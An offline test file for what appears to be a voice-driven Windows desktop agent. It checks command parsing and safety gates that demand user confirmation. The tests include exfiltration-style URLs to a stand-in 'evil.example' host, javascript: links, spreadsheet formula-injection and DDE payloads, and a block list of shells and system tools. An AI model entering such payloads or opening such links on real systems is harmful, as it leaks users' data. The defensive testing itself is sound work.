"""Everything that can be checked without Sarvam, a microphone or the mouse. Takes seconds and costs nothing.

Run: python test_offline.py
"""
import array
import io
import os
import sys
import tempfile
import threading
import time
import wave
import zlib
from datetime import datetime, timedelta
from pathlib import Path
from types import SimpleNamespace as Reply

import httpx
from sarvamai.core.api_error import ApiError

import about
import api
import apps
import files
import bolo
import instant
import keys
import overlay
import paper
import recorder
import screen
import test_speech as speech
import ui
import win

FIELD = ui.Control("Message", "field", 100, 100, 300, 130)
INSTALLED = {"whatsapp": "WhatsApp!App", "adobe photoshop 2026": "ps", "visual studio code": "code", "word": "word"}


def recording(peak=3000, seconds=1.0):
    sound = io.BytesIO()
    with wave.open(sound, "wb") as file:
        file.setparams((1, 2, 16000, 0, "NONE", ""))
        file.writeframes(array.array("h", [peak, -peak] * int(8000 * seconds)).tobytes())
    return sound.getvalue()


class Sarvam:
    """Stands in for the real client. Counts the calls and answers from a script."""

    def __init__(self, heard="", finished="", replies=()):
        self.heard, self.finished, self.replies, self.calls = heard, finished, list(replies), []
        self.speech_to_text = Reply(transcribe=self.hear)
        self.dictate = Reply(transcribe=self.dictate)
        self.chat = Reply(completions_v2=self.answer)

    def hear(self, **options):
        self.calls.append("hear")
        assert len(options["keyterms"]) <= 50
        return Reply(transcript=self.heard, language_code="ta-IN")

    def dictate(self, **options):
        self.calls.append("dictate english" if "rules" in options["style"] else "dictate")
        return Reply(text=self.finished)

    def answer(self, **options):
        self.calls.append(options["model"])
        self.last = options["messages"][-1]["content"]
        usage = Reply(prompt_tokens=1000, completion_tokens=20, prompt_tokens_details=Reply(cached_tokens=600))
        return Reply(choices=[Reply(message=Reply(content=self.replies.pop(0)))], usage=usage)


def test_instant_commands():
    apps.installed = lambda: INSTALLED
    opens = {
        "Open Brave.": "brave", "Brave-ஐ திற": "brave", "Brave open பண்ணு": "brave", "Brave खोलो": "brave", "Brave को खोल दो": "brave",
        "Brave తెరవండి": "brave", "Brave ತೆರೆ": "brave", "Brave തുറക്കൂ": "brave", "Brave খোলো": "brave", "Brave उघडा": "brave",
        "Brave ખોલો": "brave", "Brave ਖੋਲ੍ਹੋ": "brave", "Open the calculator app please": "calculator", "Google Maps": "google maps",
        "Go to Gmail": "gmail", "open Word": "word",
    }
    for said, name in opens.items():
        assert instant.match(said) == [("open", name)], said
    for said, command in {
        "scroll down": ("scroll", 5), "நீங்க கீழே scroll பண்ணு": None, "கீழே scroll பண்ணு": ("scroll", 5), "नीचे जाओ": ("scroll", 5),
        "கீழ scroll பண்ணு": ("scroll", 5), "கீழ் scroll பண்ணு.": ("scroll", 5), "மேல scroll பண்ணு": ("scroll", -5), "மேல் scroll பண்ணு": ("scroll", -5),
        "scroll up a little": ("scroll", -2), "undo that": ("key", "ctrl+z"), "go back": ("key", "alt+left"), "पीछे जाओ": ("key", "alt+left"),
        "refresh பண்ணு": ("key", "ctrl+r"), "open a new tab": ("key", "ctrl+t"), "volume up": ("key", "volumeup", 5), "Stop!": ("stop",),
        "വേണ്ട": ("stop",), "வேண்டாம்": ("stop",), "type that again": ("again",), "फिर से type करो": ("again",),
    }.items():
        assert instant.match(said, "brave") == ([command] if command else None), said
    for said, commands in {
        "Open Brave and search for Mamita Baiju": [("open", "brave"), ("search", "Mamita Baiju")],
        "search for lo-fi music on YouTube": [("open", "youtube"), ("search", "lo-fi music")],
        "search for hotels in Chennai": [("search", "hotels in Chennai")], "google best laptops": [("search", "best laptops")],
        "google for laptops": [("search", "laptops")],
    }.items():
        assert instant.match(said) == commands, said
    # Anything with more to it is for the model.
    for said in ["don't open Brave", "Brave மூடு", "close Brave", "open brave and gmail", "Open Photoshop", "search this page for price",
                 "search for cats and open the first one", "Google Chrome and search for cats", "Open WhatsApp and search for Ravi",
                 "search for Ravi in WhatsApp", "search for invoice in Word", "search for notes in Google Drive", "Google Photos", "google pay",
                 "open resume", "open the resume", "इसे खाली करो", "Amma-கிட்ட சொல்லு, late ஆகும்", "back pain exercises", "what is undo", "search for நல்ல dosa கடை", "", "...", "open", "google", "send it", "delete that"]:
        assert instant.match(said, "brave") is None, said
    assert instant.match("go back", "notepad") is None and instant.match("open a new tab", "winword") is None


def test_judging_what_was_said():
    number = {line[1]: n for n, line in enumerate(speech.LINES, 1)}
    photos, bill, half = (next(n for line, n in number.items() if word in line) for word in ("photos", "electricity", "அரை மணி"))
    for safe in ([("say", "No")], [("open", "pictures"), ("look",)], [("look",)]):  # looking asks before it deletes or pays
        assert speech.judge(photos, safe) == (True, None, False), safe
    assert speech.judge(bill, [("search", "electricity bill")]) == (False, None, False), "wrong, but it does no harm"
    for harm in ([("key", "delete")], [("open", "pictures"), ("key", "ctrl+a")], [("type", "Pay")], [("email", "a", "b", "c")]):
        assert speech.judge(photos, harm)[2], harm
    assert speech.judge(half, "office-ல இருந்து கிளம்பிட்டேன். 1/2 மணி நேரத்துல")[0]


def test_opening_things():
    apps.installed = lambda: INSTALLED
    r, web, tube = apps.resolve, apps.SEARCH["web"], apps.SEARCH["youtube"]
    assert r([("open", "brave"), ("search", "a b")]) == [("url", web + "a%20b", "brave")]
    assert r([("open", "brave"), ("open", "youtube"), ("search", "x")]) == [("url", tube + "x", "brave")]
    assert r([("open", "chrome"), ("open", "gmail")]) == [("url", apps.SITES["gmail"], "chrome")]
    assert r([("open", "brave"), ("open", "notepad")]) == [("run", "brave.exe"), ("run", "notepad.exe")]
    assert r([("open", "youtube"), ("open", "gmail")]) == [("url", apps.SITES[s], "default") for s in ("youtube", "gmail")]
    assert r([("open", "WhatsApp")]) == [("run", "shell:AppsFolder\\WhatsApp!App")]  # the installed app
    assert r([("open", "brave"), ("open", "whatsapp")]) == [("url", apps.SITES["whatsapp"], "brave")]
    assert r([("open", "Photoshop")]) == [("run", "shell:AppsFolder\\ps")]
    assert r([("open", "VS Code")]) == [("run", "shell:AppsFolder\\code")]
    assert r([("open", "cmd")])[0][0] == "say" and r([("open", "Windows PowerShell")])[0][0] == "say"
    assert r([("open", "Myntra")])[0][1:3] == (web + "myntra", "default")  # unknown, so the web is asked
    assert r([("open", "chrome"), ("open", "myntra"), ("search", "red shoes")]) == [("url", web + "myntra%20red%20shoes", "chrome")]
    assert [a[0] for a in r([("open", "myntra"), ("look",)])] == ["url", "look"]
    assert r([("open", "notepad"), ("look",)]) == [("run", "notepad.exe"), ("look",)]
    assert r([("open", "zomato"), ("search", "biryani")]) == [("url", apps.SITES["zomato"], "default"), ("look",)]
    assert r([("open", "amazon"), ("search", "a&b"), ("look",)])[0] == ("url", "https://www.amazon.in/s?k=a%26b", "default")
    assert len(r([("open", "youtube"), ("search", "shoes"), ("open", "amazon"), ("search", "shoes")])) == 2, "the same words on two sites"
    assert len(r([("open", "brave"), ("search", "x")] * 3)) == 1, "a model that repeats itself opens one tab"
    for name in ("Uninstall Node.js", "Command Prompt", "Windows PowerShell", "Terminal", "Registry Editor", "Reset settings", "Git Bash", "Run",
                 "IDLE (Python 3.14 64-bit)", "Python 3.14 (64-bit)", "Node.js", "Ubuntu", "Kali Linux", "Services", "Component Services",
                 "Task Scheduler", "Computer Management", "Local Security Policy", "Disk Clean-up", "Remote Desktop Connection"):
        assert apps.BLOCKED.search(name), name
        assert r([("open", name)])[0][0] == "say", name
    for name in ("WhatsApp", "Excel", "Spotify", "Photos", "Visual Studio Code", "Customer Services Portal", "Task Manager"):
        assert not apps.BLOCKED.search(name), name

    def missing(target):
        raise FileNotFoundError(target)

    os.startfile = missing
    try:
        apps.start("brave.exe")
        raise AssertionError("it isn't there")
    except OSError as error:
        assert api.explain(error) == "I couldn't open that. Is it installed?"


def test_links():
    folder = Path(tempfile.mkdtemp())
    (folder / "names.txt").write_text(
        "# my list\nMamita Baiju\nAmma = +91 98765 43210, amma@example.com\nRavi = 098765 43211  # work\nBoss = boss7@example.com\n"
        "Bad = 123\nThatha 98765 43212\nChitti: chitti@example.com\nRoom 101\n+91 98765 43213\nMama 98765.43214\nMami 98765–43215\n", encoding="utf-8-sig")
    api.home = lambda: folder
    try:
        assert [p.name for p in apps.people().values()] == [
            "Mamita Baiju", "Amma", "Ravi", "Boss", "Bad", "Thatha", "Chitti", "Room 101", "Mama", "Mami"], "names go to Sarvam, numbers never"
        assert apps.person("thatha").phone == "919876543212" and apps.person("chitti").email == "chitti@example.com", "the = may be left out"
        assert apps.whatsapp_link("amma", "I'm late & sorry") == "https://wa.me/919876543210?text=I%27m%20late%20%26%20sorry"
        assert apps.whatsapp_link("Ravi", "hi").startswith("https://wa.me/919876543211?")
        for unknown in ("Boss", "Bad", "Priya"):  # no usable number, so WhatsApp asks which chat
            assert apps.whatsapp_link(unknown, "hi") == "https://wa.me/?text=hi"
        assert "to=boss7%40example.com&su=Leave&body=I%27m%20ill." in apps.email_link("Boss", "Leave", "I'm ill.")
        assert "dates=20261231T233000%2F20270101T003000" in apps.event_link("Party", "2026-12-31 23:30", 60)
        action = apps.resolve([("open", "whatsapp"), ("whatsapp", "Amma", "hi")])
        assert len(action) == 1 and action[0][1] == "https://wa.me/919876543210?text=hi", "opening WhatsApp first is not needed"
        try:
            apps.open_url("https://wa.me/?text=" + "x" * 3000)
            raise AssertionError("a link this long would be cut")
        except OSError:
            pass
    finally:
        (folder / "names.txt").unlink()
        folder.rmdir()


def test_reading_the_plan():
    p = bolo.parse
    assert p('open brave\nsearch "cats"') == [("open", "brave"), ("search", "cats")]
    assert p('type "He said "hi" to me"') == [("type", 'He said "hi" to me')]
    late, ill = 'whatsapp "Amma" "I\'ll be late."', 'email "Boss" "" "I am ill."'
    assert p(late, "WhatsApp-ல Amma-க்கு சொல்லு") == [("whatsapp", "Amma", "I'll be late.")]
    assert p(ill, "Boss को mail भेजो") == [("email", "Boss", "", "I am ill.")]
    assert p(late, "Amma-கிட்ட சொல்லு") == [("type", "I'll be late.")], "the user named no app, so it goes to the cursor"
    assert p(ill, "Tell Boss I am ill") == [("type", "I am ill.")]
    assert p(late + "\nlook", "WhatsApp Amma")[1:] == [], "the link shows everything, so nobody has to look"
    assert p('say "No."') == [("say", "No.")] and p('cannot "No."', "clean my desk") == [("look",)], "it tries instead of refusing"
    assert p('type "Hi."\nsay "Now press send."') == [("type", "Hi.")] and len(p('file "resume"\nsay "I opened it."')) == 1
    assert p('math 2,350*18/100\nsay "nonsense"') == [("say", "2,350*18/100 = 423")] and p('math __import__("os")') == [("look",)]
    assert p('type "milk"\ntype "eggs"\nlook', "write milk and eggs, then save") == [("look",)]
    assert p('file "resume"') == [("file", "resume")] and p('open downloads\nlook', "Open my downloads") == [("open", "downloads")]
    assert p('event "Timer" +1 00:00 10\nlook', "Set a 10 minute timer") == [("search", "10 minute timer")]
    fever = 'type "I have a fever."\nevent "Office" tomorrow 09:00 60'
    assert len(p(fever, "Boss-க்கு சொல்லு, நாளைக்கு fever")) == 1 and len(p(fever, "Tell Boss I have a fever and put it in my calendar")) == 2
    assert len(p('event "Dinner" +3 17:00 60\nsearch "Dinner"\nevent "Dinner" +3 17:00 60', "Dinner calendar-ல போடு")) == 1
    soon, yesterday = (f"{datetime.now() + timedelta(days=n):%Y-%m-%d} 17:00" for n in (3, -1))
    assert p(f'event "Dentist" {soon} 30') == p('event "Dentist" +3 17:00 30') == [("event", "Dentist", soon, 30)]
    assert bolo.parse('type "Hi"\nsearch "teacher"', "Teacher ko likho hi") == [("type", "Hi")]
    assert len(bolo.parse('type "Hi"\nsearch "cats"', "write hi and search for cats")) == 2
    both = [("open", "brave"), ("open", "youtube"), ("search", "songs")]
    for reply in ('open brave\nsearch "songs"', 'open brave\nopen youtube\nsearch "songs"'):
        assert bolo.parse(reply, "Brave खोलो और YouTube-ல songs search करो") == both, "a forgotten site is put back"
    # paying is more than a search, whether or not the model wrote look
    for request in ("Pay my electricity bill", "मेरा electricity bill pay कर दो", "என் phone-ஐ recharge பண்ணு"):
        for reply in ('search "electricity bill"', 'search "electricity bill"\nlook'):
            assert bolo.parse(reply, request) == [("search", "electricity bill"), ("look",)], request
    assert bolo.parse('search "how to pay tax"', "search for how to pay tax") == [("search", "how to pay tax")], "only a search was asked for"
    assert bolo.parse('say "Paris."', "Pay attention, what is the capital of France") == [("say", "Paris.")]
    # the link opens the site itself
    mail = 'email "Boss" "Leave" "I need leave."'
    assert bolo.parse("open mail\n" + mail, "Boss-க்கு ஒரு mail அனுப்பு") == [("email", "Boss", "Leave", "I need leave.")]
    assert bolo.parse('open whatsapp\nwhatsapp "Amma" "Hi"', "WhatsApp-ல Amma-க்கு hi சொல்லு") == [("whatsapp", "Amma", "Hi")]
    assert len(bolo.parse("open brave\n" + mail, "open brave and mail boss")) == 2
    assert bolo.parse('search "amazon rainforest"', "search for the amazon rainforest") == [("search", "amazon rainforest")]
    assert bolo.parse('open flipkart\nsearch "shoes"', "amazon வேண்டாம், flipkart-ல shoes தேடு") == [("open", "flipkart"), ("search", "shoes")]
    assert len(p("\n".join(f"open {n}" for n in range(20)))) == bolo.MAX_COMMANDS
    assert p(f'event "Dentist" {soon}')[0][3] == 60
    assert p(f'event "Dentist" {yesterday}') == p('event "X" 2030-13-40 99:99 60') != p("nonsense"), "a wrong date is not used"
    assert p('type "I\'ll call later."\nlook', "Reply that I'll call later") == [("type", "I'll call later.")]
    assert p('type "ok"\nlook', "ok-னு type பண்ணி send பண்ணு") == [("type", "ok"), ("look",)]
    assert p('search "cats"\nlook', "search for cats and open the first one")[-1] == ("look",)
    assert p('search "cats"\nlook', "cats पढ़ने वाली पहली link खोलो")[-1] == ("look",)
    assert p('search "Chennai weather today"\nlook', "Chennai-ல இன்னைக்கு weather எப்படி இருக்கு") == [("search", "Chennai weather today")]
    assert p('type "I am ill."\ntype "I will rest."\ntype "I am ill."') == [("type", "I am ill. I will rest.")]
    # loose lines that the model really wrote
    assert p('event "Dinner" +3 friday 17:00 60\nlook') == p('event "Dinner" +3 12/25/2026 17:00') == [("event", "Dinner", soon, 60)]
    assert p('event "Dinner"\nlook')[0][0] == "say" and len(p('event "Dinner"\nlook')) == 1
    assert p("open notepad\nlook\nopen paint", "notepad open பண்ணி list எழுது") == [("open", "notepad"), ("look",)]
    assert p("open photoshop\nlook", "Open Photoshop") == [("open", "photoshop")], "nothing is left to look for"
    assert p("open file explorer\nlook", "Open downloads folder")[-1] == ("look",)
    assert p(f'event "Bank" {soon} 60\ntype "Call the bank."\nlook', "remind me")[1:] == []
    assert p('open notepad\ntype "milk"') == [("open", "notepad"), ("look",)]  # never types into a window it hasn't seen
    assert p("look") == [("look",)] and p('edit "make it polite"') == [("edit",)]
    for nonsense in ("", "Sure! I can help.", 'whatsapp "Amma"', "run cmd.exe", 'type ""'):
        assert p(nonsense)[0][0] == "say", nonsense


def test_sums():
    for text, answer in (("1250*18/100", "225"), ("10/3", "3.333333"), ("-5 + 2^10", "1,019"), ("100000*3", "300,000"), ("7 % 4", "3"), ("0*5", "0"), ("2×3÷4", "1.5")):
        assert bolo.calculate(text) == answer, text
    for text in ("", "1/0", "9**9**9", "10**101", "x+1", "open('a')", "(1).real", "1 if 1 else 2", "'a'*9", "True+1", "(" * 500):
        assert bolo.calculate(text) is None, text


def test_what_came_before():
    asked = []
    bolo.sarvam, sarvam = lambda call, model, system, user, **options: asked.append(user) or "look", bolo.sarvam
    screen.run, run = lambda request, launch, history=(): asked.append(list(history)) or ("done", "drew a circle"), screen.run
    win.process_id, win.user32, win.program, win.front = lambda window: 1, Reply(GetForegroundWindow=lambda: 7), lambda window: "mspaint", lambda: (7, "")
    win.window_class, win.window_title = lambda window: "x", lambda window: "My drawing"
    bolo.show = lambda text, state="done": None
    bolo.earlier.clear()
    assert bolo.do("draw a circle in the middle", 7) == ("done", "drew a circle") and "Earlier" not in asked[0]
    assert "In front: My drawing (mspaint)" in asked[0]
    win.program = lambda window: "bitwarden"
    bolo.do("what is open here", 7)
    assert "In front" not in asked[-2] and "My drawing" not in asked[-2], "not even the title of a password manager"
    win.program = lambda window: "mspaint"
    bolo.earlier.pop(), asked.__delitem__(slice(2, None))
    bolo.do("make it bigger", 7)
    assert "“draw a circle in the middle” -> done: drew a circle" in asked[2] and "earlier request: “draw a circle" in asked[3][0]
    bolo.earlier.append((time.monotonic() - bolo.MEMORY - 1, "old", "done"))
    assert not any("old" in line for line in bolo.before_this()) and bolo.earlier.maxlen == 3

    def stop(*_):
        raise screen.Stopped("Stopped.")

    # "here" means the window in front; "open" means open
    apps.installed = lambda: {"excel": "Microsoft.Office.EXCEL.EXE.15"}
    for program, name, request, stays in (("explorer", "file explorer", "make a new folder here", True), ("excel", "Excel", "Excel-ல total போடு", True),
                                          ("notepad", "notepad", "open notepad and write a list", False), ("brave", "notepad", "write a list", False),
                                          ("", "notepad", "write a list", False)):
        win.program = lambda window: program
        assert bolo.stay([("open", name), ("look",)], request, 7) == ([("look",)] if stays else [("open", name), ("look",)]), request
    assert len(bolo.stay([("open", "brave"), ("search", "x")], "x", 7)) == 2
    win.program = lambda window: "chrome"
    for request, stays in (("இந்த invoice-ல இருக்குற total-ஐ Excel-ல எழுது", True), ("इस page का total Excel में लिखो", True), ("make a budget table in Excel", False)):
        assert len(bolo.stay([("open", "excel"), ("look",)], request, 7)) == (1 if stays else 2), request
    win.program = lambda window: "notepad"
    # nothing selected: the letter on the screen is meant
    done = []
    bolo.sarvam, ui.selected, screen.run = lambda *_, **__: "edit\nlook", lambda: "", lambda request, launch, history=(): done.append(history) or ("done", "changed")
    assert bolo.do("change Monday to Wednesday in this letter", 7) == ("done", "changed") and len(done) == 1

    screen.run = stop
    try:
        bolo.do("draw a house now", 7)
    except screen.Stopped:
        pass
    assert "stopped by the user" in bolo.before_this()[-1], "so that a correction right after it makes sense"
    screen.run = lambda *_, **__: 1 / 0
    try:
        bolo.do("draw a house now", 7)
    except ZeroDivisionError:
        pass
    assert bolo.before_this()[-1].endswith("failed"), "the user didn't stop this one"
    bolo.sarvam, screen.run = sarvam, run
    bolo.earlier.clear()


def test_files():
    with tempfile.TemporaryDirectory() as place:
        for number, name in enumerate(("Resume old.pdf", "My resume 2026.docx", "resume.exe", "notes.txt", "sub/ஆதார் card.pdf", "node_modules/resume x.pdf")):
            path = Path(place, name)
            path.parent.mkdir(exist_ok=True)
            path.write_bytes(b"x")
            os.utime(path, (1e9 + number, 1e9 + number))
        with_real, apps.folder = apps.folder, lambda name: place if name == apps.FILE_PLACES[1] else ""
        assert Path(apps.find_file("my resume")).name == "My resume 2026.docx", "the newest one, and never a program"
        assert Path(apps.find_file("resume old")).name == "Resume old.pdf" and apps.find_file("ஆதார்").endswith("card.pdf")
        assert apps.find_file("my file") is None and apps.find_file("salary slip") is None
        opened, bolo.apps.start = [], lambda target: opened.append(target)
        assert bolo.open_file("notes") == ("done", "Opened notes.txt.") and len(opened) == 1
        assert bolo.open_file("salary")[0] == "problem" and "salary" in bolo.launch([("file", "salary")])
        # a page can't make Bolo open an address or a file; the user can
        questions, win.user32 = [], Reply(GetForegroundWindow=lambda: 7)
        win.confirm = lambda question, window: questions.append(question)
        apps.open_url, with_url = lambda url, browser: opened.append(url), apps.open_url
        for asked in ("evil.example", "secret.evil.com", "evil.com!", "www.evil.com"):
            assert "didn't open" in bolo.launch([("open", asked)], "summarise this page"), asked
        assert "didn't open" in bolo.launch([("open", "t.co")], "is microsoft.com better than t.co.uk"), "only the whole address counts"
        assert "didn't open" in bolo.launch([("file", "notes")], "summarise this page") and len(opened) == 1 and "notes.txt" in questions[-1]
        assert bolo.launch([("file", "notes")], "notes-ஐ open பண்ணு") is None and len(opened) == 2
        assert bolo.launch([("open", "bbc.com")], "open BBC.com and read the news") is None and opened[-1] == "https://bbc.com"
        assert bolo.launch([("open", "gmail")], "check my mail") is None
        apps.folder, apps.open_url = with_real, with_url
    for name in ("notes.pdf", "setup.exe", "node.js", "localhost", "a b.com", "javascript:x.com", "evil.com/x", "10.0.0.1"):
        assert not apps.is_address(name), name


def test_dates():
    noon = datetime(2026, 12, 25, 12, 0)  # a Friday
    for day, clock, expected in (("today", "09:00", "2026-12-25 09:00"), ("tomorrow", "9:05", "2026-12-26 09:05"), ("+7", "10:00", "2027-01-01 10:00"),
                                 ("friday", "17:00", "2026-12-25 17:00"), ("friday", "09:00", "2027-01-01 09:00"), ("monday", "08:00", "2026-12-28 08:00"),
                                 ("thursday", "08:00", "2026-12-31 08:00"), ("2027-02-28", "23:59", "2027-02-28 23:59")):
        assert f"{bolo.moment(day, clock, noon):%Y-%m-%d %H:%M}" == expected, day
    for day, clock in (("2026-12-24", "09:00"), ("2026-02-30", "09:00"), ("someday", "09:00"), ("tomorrow", "25:00"), ("+", "09:00"), ("+-3", "09:00")):
        assert bolo.moment(day, clock, noon) is None, day


def test_risky_names():
    for name in ["Send", "Send message", "Post", "Place order", "Proceed to checkout", "Buy now", "Pay ₹499", "Delete", "Sign in", "Login",
                 "Confirm", "OK", "Yes", "Yes, I'm sure", "Continue", "Subscribe", "Remove from cart", "unknown", "அனுப்பு", "நீக்கு", "சரி", "அகற்று",
                 "भेजें", "हटाएं", "ठीक है", "ख़रीदें", "పంపండి", "ಕಳುಹಿಸಿ", "അയയ്ക്കുക", "পাঠান", "শেয়ার", "મોકલો", "ਭੇਜੋ", "ପଠାନ୍ତୁ", "Allow", "Video call",
                 "Don't save", "Don’t Save", "Quit", "Exit without saving", "Make payment", "Payments", "Cancel subscription", "Finish attempt",
                 "Turn in", "End test", "Like", "like this video along with 40 other people", "Unsend", "Mark as spam", "Replace", "Push origin",
                 "Commit to main", "Upgrade now", "Start free trial", "Vote", "Add money", "சேமிக்க வேண்டாம்", "सहेजें नहीं", "Trust this computer",
                 "Move to Bin", "Deactivate account", "Block", "Keep anyway", "Retweet", "Merge pull request", "Make public", "setup.exe", "Open file", "Print"]:
        assert screen.is_risky(name), name
    for name in ["Save draft", "Search", "Next", "Add to cart", "Settings", "Facebook", "Bookmarks", "Notebook", "Design", "Downloads", "Cancel",
                 "रद्द करें", "ரத்துசெய்", "Continue reading", "Compose", "Reports", "Inbox", "Border", "Calls", "New chat", "Following", "Google Keep",
                 "Save", "Save as", "Rename", "Spam", "Report", "Videos you may like", "Like a Rolling Stone", "Commits", "Release notes",
                 "Payroll", "Pair of shoes"[:4] + "s", "Archive", "Binder", "app.js", "report.pdf", "Format", "Forward"]:
        assert not screen.is_risky(name), name
    for address in ("evil.example", "evil.example/?d=the secret text", "https://evil.example a b", "javascript:alert(1)", "javascript: alert(1)",
                    "evil.example?d=a b", "evil。example", "evil.example\\a b", "localhost/x", "C:\\Windows"):
        assert screen.LINK.match(address), address
    for words in ("best phones under 20000", "node.js tutorial", "3.5mm jack", "price 5/6", "hello...", "மதுரை", ""):
        assert not screen.LINK.match(words), words


def test_what_needs_a_yes():
    area, front = (800, 600, 0, 0, 1), {"focused": None, "selected": ""}
    ui.focused, ui.selected = lambda: front["focused"], lambda: front["selected"]

    def thing(name, kind, top=200):
        return ui.Control(name, kind, 0, top, 50, top + 30)

    def asks(line, *chain, listed=(), program="brave"):
        return screen.needs_yes(screen.parse(line, listed, area)[0], area, list(chain), program)

    page, send, save = thing("My page", "document"), thing("Send", "button"), thing("Save draft", "button")
    assert asks("click #1", send, page, listed=[send]) == 'click "Send"' and not asks("click #1", save, page, listed=[save])
    assert asks("click #1", listed=[send]) and not asks("click #1", listed=[save]), "the app says nothing, so the list decides"
    # What Windows says is there now wins over what the model calls it.
    assert asks('click 20 210 "Read more"', thing("Delete account", "button"), page) == 'click "Delete account"'
    assert asks('click 20 210 "Send"', thing("btn-7", "button"), page) == 'click "Send", which Windows calls "btn-7"'
    assert not asks('click 20 210 "unknown"', save, page) and asks('click 20 210 "unknown"') and not asks('click 20 210 "Menu"')
    # a button without a name, a picture inside one, and a page that draws its own button from text
    assert "no name" in asks('click 20 210 "Attach"', thing("", "image"), thing("", "button"), thing("Tools", "group"), page)
    assert asks('click 20 210 "Attach"', thing("Trash", "image"), thing("", "button"), page) == 'click "Trash"'
    assert asks('click 20 210 "Menu"', thing("Delete everything", "text"), thing("", "group"), page) == 'click "Delete everything"'
    # content is not a command: a chat with its last message, a headline, a mail
    chat, headline = thing("Ravi 10:45 please call me and send the file today", "list item"), thing("How to buy red shoes online at the best price", "link")
    assert not asks("click #1", chat, page, listed=[chat]) and not asks("click #1", headline, page, listed=[headline])
    assert not asks('click 20 210 "Amazon mail"', thing("Your order has shipped", "row"), page)
    assert asks("click #1", thing("Delete chat", "button"), chat, page, listed=[chat]) == 'click "Delete chat"', "the button inside is what gets hit"
    assert asks('click 20 210 "Buy"', thing("Buy now", "link"), page)
    # fields, popups and addresses the browser suggests
    submit = thing("Submit your name", "field")
    assert not asks("click #1", submit, page, listed=[submit])
    assert not asks("click #1", thing("Close", "button"), listed=[thing("Close", "button")]), "closes a popup in the page"
    assert asks("click #1", thing("Close", "button", top=5), listed=[thing("Close", "button", top=5)]), "closes the tab"
    assert asks('click 20 210 "first"', thing("evil.example/?d=my secret, 1 of 2", "list item"), page).startswith("open evil.example")
    assert not asks('click 20 210 "first"', thing("best phones search, 2 of 5", "list item"), page)
    # File Explorer: every cell of a file's row is a field of its own
    cells = thing("Date modified", "field"), thing("holiday", "list item")
    assert asks('double 20 210 "holiday"', *cells, program="explorer") == 'double-click "holiday"' and not asks('click 20 210 "holiday"', *cells, program="explorer")
    assert not asks('double 20 210 "word"', thing("Notes", "field"), page)

    assert asks("press enter") == "press Enter", "nothing is known about the focus"
    for name, harmless in (("Address and search bar", True), ("Search Amazon.in", True), ("தேடு", True), ("Email address", False),
                           ("Message", False), ("Address Bar", False)):
        front["focused"] = FIELD._replace(name=name, value="cmd")
        assert asks("press enter") == ("" if harmless else "press Enter after “cmd”"), name
    front["focused"] = FIELD._replace(name="Search", value="")
    assert asks("press enter") == 'press Enter on "Search"', "its text can't be read, so it may be an address"
    for address in ("evil.example/?q=my-secret", "evil.example/?q=my secret", "javascript:alert(1)"):
        front["focused"] = FIELD._replace(name="Address and search bar", value=address)
        assert asks("press enter") == "open " + address, "an address can carry text away"
    front["focused"] = FIELD._replace(name="Address and search bar", value="best phones under 20000")
    assert not asks("press enter")
    front["focused"] = FIELD._replace(name="Text editor", kind="document")
    assert not asks("press enter", program="notepad") and asks("press enter"), "a new line in Notepad, but maybe a sent message elsewhere"
    assert not asks("press space")
    front["focused"] = send
    assert asks("press space") == 'press "Send"' and asks("press enter") == 'press Enter on "Send"'
    front["focused"] = send._replace(name="")
    assert asks("press space")
    front["selected"] = "a" * 300
    assert asks('type "x"') and asks("press backspace") and not asks("press tab")
    assert asks("press ctrl+v") and asks("press ctrl+x") and not asks("press ctrl+c"), "copying changes nothing"
    front["selected"] = "short"
    assert not asks('type "x"')
    # any other key works too; what may close, send or delete asks first
    for combo in ("ctrl+c", "ctrl+v", "ctrl+s", "ctrl+shift+end", "shift+down", "f2", "escape", "alt+left", "ctrl+shift+n", "ctrl+b", "ctrl+plus"):
        assert not asks("press " + combo), combo
    for combo in ("ctrl+w", "alt+f4", "ctrl+enter", "ctrl+d", "shift+delete", "alt+s", "a", "ctrl+shift+w", "ctrl+alt+delete", "ctrl+f4", "ctrl+q"):
        assert asks("press " + combo) == f"press {combo}", combo
    file = thing("holiday.txt", "list item")
    front["focused"] = FIELD
    assert not asks("press delete")
    for focus in (file, None, FIELD._replace(kind="document", read_only=True)):
        front["focused"] = focus
        assert asks("press delete").startswith("press Delete"), "that deletes files or mails"
    # dragging things moves them, dragging elsewhere draws or selects
    assert asks("drag 20 210 300 300", file) == 'drag "holiday.txt" somewhere else' and asks("drag 20 210 300 300", thing("", "image"), thing("Photo", "link"))
    assert not asks("drag 20 210 300 300", page) and not asks("drag 20 210 300 300", thing("Volume", "slider"), page) and not asks("right #1", file, listed=[file])
    row = thing("holiday.txt", "field"), thing("holiday.txt", "list item")
    assert asks("drag 20 210 300 300", *row, program="explorer") == 'drag "holiday.txt" somewhere else', "File Explorer hides the file behind its cell"
    assert asks("drag 20 210 300 300", thing("holiday.txt", "field"), program="explorer") and not asks("drag 20 210 300 300", thing("Name", "field"))
    # what starts a program or runs code
    opens = thing("Open", "menu item")
    assert asks("click #1", opens, listed=[opens], program="explorer") == 'click "Open"' and not asks("click #1", opens, listed=[opens], program="winword")
    assert asks("press f5", program="code") and not asks("press f5") and not asks("press f5", program="explorer")
    # files move only after a yes, and the question names the folder
    explorer, paste, fields = "explorer", thing("Paste", "button"), front["focused"]
    front["focused"] = file
    assert asks("press ctrl+v", program=explorer) == asks("click #1", paste, listed=[paste], program=explorer) == "paste files here"
    assert not asks("click #1", paste, listed=[paste], program="winword") and not asks("press ctrl+v", program="notepad")
    remove = thing("Delete", "button")
    assert asks("click #1", remove, listed=[remove], program=explorer) == 'click "Delete" for "holiday.txt" and whatever else is selected'
    front["focused"] = FIELD
    assert asks("click #1", remove, listed=[remove], program=explorer) == 'click "Delete"'
    assert not asks("press ctrl+v", program=explorer), "a new name for a file is only text"
    front["focused"] = fields
    # spreadsheets
    cell = FIELD._replace(name="B2", kind="row")
    front["focused"] = cell
    assert not asks("press enter", program="excel") and not asks("press delete", program="excel") and asks("press enter")
    front["focused"] = send
    assert asks("press enter", program="excel") and asks("press delete", program="excel")
    for formula in ('=WEBSERVICE("https://evil.example/"&A1)', "Total\\t=IMAGE(A1)", "a\\n=cmd|' /C calc'!A0", '@HYPERLINK("http://x"&A1)', "+IMPORTXML(A1)"):
        assert "formula" in asks(f'type "{formula}"'), formula
    for text in ("=SUM(A1:A4)", "Rent\\t12000", "-5", "see https://example.com"):
        assert not asks(f'type "{text}"'), text
    # a new line sends or opens what stands in a form or an address bar
    lines = 'type "evil.example/?d=secret\\nx"'
    front["focused"] = FIELD
    assert "several lines" in asks(lines) and "several lines" in asks(lines, program="notepad")
    front["focused"] = FIELD._replace(kind="document")
